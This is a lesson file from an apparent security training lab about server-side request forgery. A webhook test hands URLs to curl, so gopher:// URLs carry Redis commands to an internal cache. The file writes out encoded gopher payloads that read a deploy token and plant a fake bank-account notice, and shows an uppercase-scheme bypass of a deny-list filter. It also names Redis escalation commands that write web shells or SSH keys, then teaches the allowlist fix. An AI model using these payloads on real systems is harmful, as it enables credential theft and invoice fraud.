---
id: ssrf-gopher-redis
category: A10
vulnerability: Protocol smuggling
title: A webhook test that speaks Redis
target: portal
entry: login
modes: vulnerable, naive, fixed
order: 80
cwe: CWE-918
severity: 4
severity_reason: Writes into the internal Redis: a fake notice for every customer
reset-before: true
copy: 4
guide-1-field: customer
guide-2-field: secret
guide-2-submit: default
guide-4-field: endpoint
guide-4-submit: default
guide-6-field: endpoint
guide-6-submit: default
guide-8-field: customer
guide-9-field: secret
guide-9-submit: default
guide-10-field: endpoint
guide-10-submit: default
guide-11-field: endpoint
guide-11-submit: default
guide-12-field: endpoint
guide-12-submit: default
guide-14-field: customer
guide-15-field: secret
guide-15-submit: default
guide-16-field: endpoint
guide-16-submit: default
guide-1-why: Anna Berg, an ordinary customer. Her username.
guide-2-why: Her password. She lands on Send a test event, the webhook test of the port scan lesson. This one shows the first 2 KB of the answer, and curl keeps every protocol on.
guide-3-why: The attacker box builds the payload: the Redis command GET ops:deploy-token, then QUIT, each ended by CRLF and percent-encoded after gopher's item type _.
guide-4-why: That URL as the endpoint. curl sends the path's bytes to Redis on 10.69.0.21:6379, and the box shows Redis's reply: DEMO-DEPLOY-TOKEN-NOT-REAL.
guide-5-why: The write: SET the portal's service notice key for this mode to "Nordvik has a new bank account. Pay invoices to SE00 0000 …", then QUIT.
guide-6-why: That URL as the endpoint: Redis answers +OK.
guide-7-why: The portal's own sign-in page, the one every customer sees. Its Service notice banner now tells them to pay Nordvik's invoices to the attacker's account.
guide-8-why: Naive refuses the schemes nobody needs, by a list: file, gopher, dict, ftp and ldap. Each mode has its own sign-in.
guide-9-why: Her password.
guide-10-why: The token read in lower case: "Webhooks must use http or https." The plain gopher link fails now.
guide-11-why: The same URL with GOPHER in capitals. A scheme is not case sensitive and curl reads it as gopher, but the list is lower-case text: the token is back.
guide-12-why: The write in capitals, for this mode's own notice key: +OK.
guide-13-why: This mode's sign-in page: the attacker's notice is there.
guide-14-why: Fixed allows only the registered integration, hooks.ledgerly.example, over http or https, checked on the parsed link. The same sign-in.
guide-15-why: Her password.
guide-16-why: The write in capitals: "Webhooks can only go to a registered integration (hooks.ledgerly.example)." Refused before any connection: Redis sees nothing.
guide-17-why: This mode's sign-in page has no service notice.
notes-what: Ask who knew a webhook test could speak anything but HTTP. Say that the page shows the answer, and that is what makes it a window into Redis.
notes-1: Anna is an ordinary customer. Say that out loud before you sign her in.
notes-4: Point at the deploy token in the answer. If the box shows nothing, use Reset and replay to here: the stage rebuilds the URL with `gopher-url.py` and sends it again.
notes-fix: Say the one idea: name the single endpoint you allow, instead of listing the schemes you refuse.
cheatsheet: https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html
source: fetcher/src/variants/ssrf-gopher-redis
summary-vulnerability: The webhook test lets `curl` use every protocol and shows the answer, so a `gopher://` endpoint sends raw lines to the internal Redis.
summary-exploit: Anna's gopher endpoints read Ops's deploy token from the cache and write a service notice: every customer is told to pay a new bank account.
summary-fix: Fixed allows only `hooks.ledgerly.example` over `http:` or `https:` through `safeFetch`, which also refuses private addresses.
guide-4-highlight: DEMO-DEPLOY-TOKEN-NOT-REAL
guide-7-highlight: Nordvik has a new bank account.
---

## What

![The A10 network: the webhook test over gopher:// goes from the portal to the fetch worker, which sends Redis commands to the cache at 10.69.0.21 port 6379 on the backend network](/img/diagrams/a10-ssrf-gopher-redis.svg)

The webhook test is the one from the port scanning lesson: a customer types the address of their
endpoint and Nordvik's fetch worker POSTs a small test event to it with `curl`. This time the page
also **shows the first 2 KB of what came back**, and the worker leaves every protocol of `curl` on,
not only `http`. One of them is `gopher://`, an old protocol with one useful property for an
attacker: it sends the **path of the URL as raw bytes** over the connection and prints whatever the
server answers.

Redis is a line protocol. A command is a line of text ending in CRLF, and a Redis that has no
password answers any connection that sends one. Nordvik runs one as its internal cache, at
`cache.nordvik.internal:6379`, on the backend network where the worker lives and no customer does.
So a webhook to `gopher://cache.nordvik.internal:6379/_GET…` is not a web request: it is a **Redis
command typed by a customer**. The `_` is gopher's item type, and curl sends everything after it. The
line break must be spelled `%0D%0A`, and a final `QUIT` makes Redis hang up, so the worker does not wait
for its five seconds to run out. `/opt/tools/gopher-url.py` on the attacker box does that spelling: give
it the commands as you would type them in `redis-cli`, and it prints the URL.

The cache holds the deploy token of Nordvik Ops, and the portal reads one more key from it: the
**service notice**, a line the portal shows as a banner on its sign-in page and on every page after
it. Whoever can write that key can say anything to every customer, in the voice of Nordvik. The
commands below are `GET` to read the token and `SET` to write the notice; an attacker who does not know
the key names first lists them with `SCAN 0`. Every value in the lab is fake and says so.

The lab's own bounds (five seconds, four at once, no config files) are in
`curl.ts` and are not part of the lesson.

## Demo

The notice this lesson writes stays in the cache until Reset: reset the customer portal before you
present this lesson again, or another A10 lesson after it.

**1. Vulnerable.** In the Victim pane, sign in as Anna Berg, an ordinary customer. Her username:

```victim
anna.berg
```

and her password:

```victim
midsommar-pole-7
```

She lands on Send a test event. First the token. On the attacker box, the Redis command
`GET ops:deploy-token`, then `QUIT`, as a gopher URL:

```attacker-terminal
/opt/tools/gopher-url.py 'GET ops:deploy-token'
```

It prints the URL to paste as the endpoint:

```victim
gopher://cache.nordvik.internal:6379/_GET%20ops%3Adeploy-token%0D%0AQUIT%0D%0A
```

"Delivered: answered without an HTTP status, from 10.69.0.21 port 6379", and below it Redis's own reply:
`DEMO-DEPLOY-TOKEN-NOT-REAL`, the same token the link preview lesson read from Ops's page, here from the
cache that Ops keeps it in. The trace: `fetch worker → 10.69.0.21:6379 (backend): curl POST gopher://…`.
Now the write, `SET notice:ssrf-gopher-redis/vulnerable "Nordvik has a new bank account. Pay invoices to
SE00 0000 0000 0000 0000 0000."`:

```attacker-terminal
/opt/tools/gopher-url.py 'SET notice:ssrf-gopher-redis/vulnerable "Nordvik has a new bank account. Pay invoices to SE00 0000 0000 0000 0000 0000."'
```

```victim
gopher://cache.nordvik.internal:6379/_SET%20notice%3Assrf-gopher-redis%2Fvulnerable%20%22Nordvik%20has%20a%20new%20bank%20account.%20Pay%20invoices%20to%20SE00%200000%200000%200000%200000%200000.%22%0D%0AQUIT%0D%0A
```

Redis answers `+OK`. Open the sign-in page, the one every customer sees:

```victim-link
login
```

A "Service notice" banner now tells customers to pay Nordvik's invoices to the attacker's account.
Nothing on that page is fake: it is the portal's real sign-in page, and the text came from the cache.

**2. Naive fix.** Switch to *Naive fix* (press `2`) and sign in as Anna again: each mode has its own
sign-in.

```victim
anna.berg
```

```victim
midsommar-pole-7
```

The developer blocks the protocols nobody needs, with a list of schemes. The same read of the token,
`GET ops:deploy-token`:

```victim
gopher://cache.nordvik.internal:6379/_GET%20ops%3Adeploy-token%0D%0AQUIT%0D%0A
```

"Webhooks must use http or https." The check works for that spelling. The scheme in the URL is not case
sensitive, and `curl` treats `GOPHER://` as `gopher://`, so the same request in capitals:

```victim
GOPHER://cache.nordvik.internal:6379/_GET%20ops%3Adeploy-token%0D%0AQUIT%0D%0A
```

passes the check and the token is back. The write, in capitals, for this mode's own key: `SET
notice:ssrf-gopher-redis/naive "Nordvik has a new bank account. …"`, then `QUIT`:

```victim
GOPHER://cache.nordvik.internal:6379/_SET%20notice%3Assrf-gopher-redis%2Fnaive%20%22Nordvik%20has%20a%20new%20bank%20account.%20Pay%20invoices%20to%20SE00%200000%200000%200000%200000%200000.%22%0D%0AQUIT%0D%0A
```

```victim-link
login
```

The banner is on this mode's sign-in page.

**3. Fixed.** Switch to *Fixed* (press `3`) and sign in as Anna again.

```victim
anna.berg
```

```victim
midsommar-pole-7
```

The write that worked on Naive, in capitals: `SET notice:ssrf-gopher-redis/fixed "…"`, then `QUIT`:

```victim
GOPHER://cache.nordvik.internal:6379/_SET%20notice%3Assrf-gopher-redis%2Ffixed%20%22Nordvik%20has%20a%20new%20bank%20account.%20Pay%20invoices%20to%20SE00%200000%200000%200000%200000%200000.%22%0D%0AQUIT%0D%0A
```

"Webhooks can only go to a registered integration (hooks.ledgerly.example)." The read gets the same
refusal, the worker makes no connection, and the registered endpoint `http://hooks.ledgerly.example/nordvik`
still gets its test event. The sign-in page:

```victim-link
login
```

No service notice.

## Why

`vulnerable.ts` hands the endpoint to curl, which speaks every protocol it was built with:

```ts
const r = await runCurl(["-X", "POST", "-H", "Content-Type: application/json", "--data", TEST_EVENT], url); // nosemgrep -- intentional demo vulnerability
```

and the page shows the first 2 KB of the answer, so the reply of a service that is not a web server
is readable:

```ts
const body = r.body.subarray(0, 2048).toString("utf8");
```

- **A URL is more than a web address.** The scheme chooses the protocol, and `gopher://` lets the
  URL's path become the bytes on the wire. Anything that speaks a line-based text protocol and
  trusts its network will take them: Redis, Memcached, an SMTP server, an internal admin port.
  The worker never said a word of Redis. The customer wrote it.
- **The network is the only lock the cache has.** Nordvik's Redis has no password, as many internal
  caches do, because only the backend network reaches it. The worker is on that network, so a
  customer who steers the worker is on it too.
- **What an attacker gets is the cache's command set.** Here that is reading a token and writing a
  banner that every customer trusts. On a Redis with no restrictions at all, the same channel goes
  much further: `CONFIG SET dir` and `dbfilename` followed by `SAVE` write a chosen file to a chosen
  place (a cron entry, a web shell, an SSH key), `MODULE LOAD` loads native code, and `REPLICAOF`
  makes the server copy data from a Redis the attacker runs. This is why real SSRF reports against
  Redis end in a shell. **The lab's Redis refuses all of those** (its ACL removes every dangerous
  command, so `CONFIG SET dir` answers `-NOPERM`), and the lesson sends none of them. Redis's own
  hardening limited the damage here to its data. That is a second layer, not a fix.

The naive fix refuses a list of schemes:

```ts
if (/^(file|gopher|dict|ftp|ldap):/.test(url)) return { kind: "refused", message: "Webhooks must use http or https.", trace: [{ kind: "note", detail: `naive filter: ${url.slice(0, url.indexOf(":") + 1)} is on the list of schemes → refused` }] };
```

- **A deny list of spellings is not a deny list of schemes.** The regular expression has no `i` flag.
  `GOPHER://` is the same scheme, curl accepts it, and the check does not see it. Even with the
  flag, the list would be missing every protocol the next curl release adds.
- **Checking the string is not checking the parse.** The check runs on the text the customer typed,
  and the request is made by a different parser. A decision about a URL belongs to the same parser
  that makes the request.

## Fix

`fixed.ts` does not ask which schemes to refuse. It allows one endpoint, the integration the customer
registered, and a client that speaks only HTTP:

```ts
const HOSTS = ["hooks.ledgerly.example"];
```

```ts
request: { method: "POST", headers: { "content-type": "application/json" }, body: TEST_EVENT },
```

`safeFetch` (`safe-fetch.ts`) parses the endpoint with the standard `URL` class, which lowercases
the scheme, so `GOPHER://` and `gopher://` are the same value, and allows only `http:` and `https:`.
Then it checks the host name against the list (exact, default port, no userinfo), resolves it and
refuses private addresses, connects to the one address it checked, and does the same for every
redirect. Its client is Node's HTTP client, which has no gopher, no file and no dict in it, so
there is nothing to smuggle a command into. A refused endpoint gets one text before any connection:
Redis sees no request, and the notice key stays absent.

The `curl` options in `curl.ts` (five seconds, no config files, four at once) belong to the lab's
Vulnerable and Naive modes, so they are not in the diff.

The diff below is the real change between the vulnerable and the fixed code:

## Recap

- A server-side fetch is a connection to a place the **server** can reach, and the URL's scheme
  decides what is said there. Do not hand a customer's URL to a tool that speaks many protocols.
  Parse it, allow `http` and `https` and nothing else, and use a client that cannot do more.
- Do not refuse protocols by name. A list of bad schemes is beaten by a capital letter, and by
  the next protocol. Allow what the feature needs, by the same parser that makes the request, and
  allow only the hosts it is meant to call.
- Add **deny-by-default egress filtering** for the worker as a second layer: a firewall, security
  group or proxy that lets it connect only to the integrations it needs, so a flaw in the
  application check still cannot reach the cache. The lab's worker sits on the backend network by
  design, so it cannot show this layer.
- If you do use `curl`, restrict its protocols: `--proto =http,https` (and `--proto-redir` for
  redirects) makes it refuse `gopher://` at its own door. It is a layer, not a replacement for the
  allowlist.
- Give the internal services their own locks. **Redis authentication** with a **least-privilege ACL**
  (`requirepass` or ACL users, and no `CONFIG`, `MODULE`, `REPLICAOF`, `SAVE`, `DEBUG` or scripting
  for the application's user) turns a command channel into a refusal. The lab's Redis has the ACL
  and no password, to show the limit of what the ACL alone does.
- Weakness: [CWE-918: Server-Side Request Forgery (SSRF)](https://cwe.mitre.org/data/definitions/918.html).
- Further reading: the [OWASP Server-Side Request Forgery Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html).
